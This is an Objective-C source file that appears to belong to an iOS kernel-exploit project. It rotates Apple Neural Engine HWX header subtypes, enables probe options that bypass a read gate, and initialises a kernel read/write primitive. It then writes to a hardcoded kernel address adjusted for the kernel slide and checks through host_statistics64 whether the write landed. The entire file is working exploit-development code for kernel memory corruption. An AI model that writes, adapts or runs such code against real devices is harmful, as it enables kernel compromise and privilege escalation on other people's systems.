// Sweep outgoing HWX header CPU-subtype (+0x08) and test whether a store lands
// using pure userland host_statistics64 count readback (no ANE read).
#import "store_probe.h"
#import "krw.h"
#import <mach/mach.h>
#import <mach/host_info.h>

extern void LPAppendLineForUI(NSString *line);
static void SPLog(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSLog(@"[sp] %@", line);
    LPAppendLineForUI(line);
}

static uint32_t QueryF3Count(void) {
    uint32_t w[16] = {0}; mach_msg_type_number_t c = 16;
    kern_return_t kr = host_statistics64(mach_host_self(), 3, (host_info64_t)w, &c);
    return kr == KERN_SUCCESS ? c : 0xdead;
}

void StoreProbeStart(void (^finished)(BOOL ok, NSString *summary)) {
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        uint32_t subtypes[] = {5, 4, 7, 11};
        NSString *idxPath = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/subtype_idx.txt"];
        NSInteger idx = [[NSString stringWithContentsOfFile:idxPath
                          encoding:NSUTF8StringEncoding error:NULL] integerValue];
        if (idx < 0 || idx >= 4) idx = 0;
        uint32_t sub = subtypes[idx];

        NSString *opt = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/enable_a15_krw_io"];
        [@"1" writeToFile:opt atomically:YES encoding:NSUTF8StringEncoding error:NULL];

        krw_probe_override_sink(0, 0);
        krw_probe_override_carrier_route(1);  // direct precompiled route
        krw_probe_bypass_read_gate(1);
        krw_probe_set_hwx_subtype(sub);

        SPLog(@"=== HWX SUBTYPE TEST %ld/4: rewriting +0x08 to %u ===", (long)idx+1, sub);

        if (!krw_is_ready()) {
            int st = krw_init(^(NSString *l) { SPLog(@"%@", l); });
            if (st != KRWStatusOK) {
                NSString *m = [NSString stringWithFormat:@"subtype %u init failed: %@", sub, krw_last_error()];
                SPLog(@"%@", m);
                NSInteger next = idx < 3 ? idx + 1 : 0;
                [[NSString stringWithFormat:@"%ld", (long)next]
                    writeToFile:idxPath atomically:YES encoding:NSUTF8StringEncoding error:NULL];
                if (finished) finished(NO, m);
                return;
            }
        }

        KRWInfo info = krw_info();
        uint64_t table = 0xfffffff00acec0c8ULL + info.kernelSlide;
        uint64_t slot7Count = table + 7 * 0x28 + 0x20;

        // warm cache
        QueryF3Count();
        uint32_t c0 = QueryF3Count();
        int w1 = krw_kmax64(slot7Count, 8);
        uint32_t c1 = QueryF3Count();
        // restore
        krw_kzero64(slot7Count);
        krw_kmax64(slot7Count, 4);
        uint32_t cRest = QueryF3Count();

        SPLog(@"SUBTYPE %u RESULT: f3 count %u -> max64(%d) -> %u (restored %u)", sub, c0, w1, c1, cRest);
        BOOL landed = (c1 != c0 && c1 != 0xdead);
        NSString *summary = [NSString stringWithFormat:
            @"subtype %u: init OK, f3 count %u -> %u (landed=%d)", sub, c0, c1, landed];

        NSInteger next = idx < 3 ? idx + 1 : 0;
        [[NSString stringWithFormat:@"%ld", (long)next]
            writeToFile:idxPath atomically:YES encoding:NSUTF8StringEncoding error:NULL];
        if (finished) finished(landed, summary);
    });
}
